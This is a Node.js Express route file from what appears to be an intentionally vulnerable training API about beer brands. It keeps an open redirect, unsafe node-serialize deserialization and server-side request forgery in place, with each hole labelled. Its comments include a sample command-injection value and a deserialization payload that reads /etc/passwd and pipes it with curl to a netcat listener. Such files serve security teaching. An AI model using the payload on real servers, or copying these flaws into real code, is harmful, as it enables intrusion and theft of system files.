'use strict';

// Add HTML escaping function
const escapeHtml = (unsafe) => {
    if (typeof unsafe !== 'string') return String(unsafe);
    return unsafe
        .replace(/&/g, "&amp;")
        .replace(/</g, "&lt;")
        .replace(/>/g, "&gt;")
        .replace(/"/g, "&quot;")
        .replace(/'/g, "&#039;");
};

module.exports = (app, db) => {

    //Get System/ warehouse information
    /**
     * GET /v1/status/{brand}
     * @summary Check if brand website is available through curl (RCE - Remote Code Execution)
     * @description command execution - brand="bud | whoami"
     * @tags system
     * @param {string} brand.path.required - the beer brand you want to test
     */
    app.get('/v1/status/:brand', (req, res) => {
        const axios = require('axios');
        const brand = encodeURIComponent(req.params.brand);
        const url = `https://letmegooglethat.com/?q=${brand}`;
        
        axios.get(url, { 
            timeout: 5000,
            headers: {
                'User-Agent': 'Mozilla/5.0 (Security Test)'
            }
        })
        .then(response => {
            // Escape HTML to prevent XSS
            const safeOutput = escapeHtml(response.data);
            res.send(safeOutput);
        })
        .catch(error => {
            console.error('Error:', error);
            res.status(500).send('Error occurred while checking status');
        });
    });

    //redirect user to brand
    /**
     * GET /v1/redirect/
     * @summary Redirect the user the beer brand website (Insecure redirect)
     * @Author 
     * @tags system
     * @param {string} url.query.required - the beer brand you want to redirect to
     */
    app.get('/v1/redirect/', (req, res, next) => {
        var url = req.query.url;
        console.log(url);
        if (url) {
            // TO BE FIXED (V10) - will fix open redirect later
            res.redirect(url);
        } else {
            next();
        }
    });

    //initialize list of beers
    /**
     * POST /v1/init/
     * @summary Initalize beers from object (Insecure Object Deserialization)
     * @description 
            {"rce":"_$$ND_FUNC$$_function ()
            {require('child_process').exec(
            '/bin/sh -c \"cat /etc/passwd | tr \'\n\' \' \' | curl -d @- localhost:4444\"',
            function(error, stdout, stderr)
            {console.log(stdout) }
            );} () "}


            netcat -l 4444
     * @Author Insecure Object Deserialization
     * @tags system
     * @param {object} request.body.required - the beer brand you want to test
     */
    app.post('/v1/init', (req, res) => {
        var serialize = require('node-serialize');
        const body = req.body.object;
        var deser = serialize.unserialize(body);
        console.log(deser);
        res.send('Deserialization attempted');
    });

    //perform a test on an endpoint
    /**
     * GET /v1/test/
     * @summary Perform a get request on another url in the system (SSRF - Server Side Request Forgery)
     * @tags system
     * @param {string} url.query.required - the beer brand you want to redirect to
     */
    app.get('/v1/test/', (req, res) => {
        var requests = require('axios');
        var url = req.query.url;
        console.log(url);
        if (url) {
            requests.get(url)
                .then(Ares => {
                    //console.log(Ares);
                    res.json({ response: Ares.status });
                    console.log(`statusCode: ${Ares.status}`);
                })
                .catch(error => {
                    console.error(error);
                    res.json({ response: error });
                });
        } else {
            res.json({ error: "No url provided" });
        }
    });
};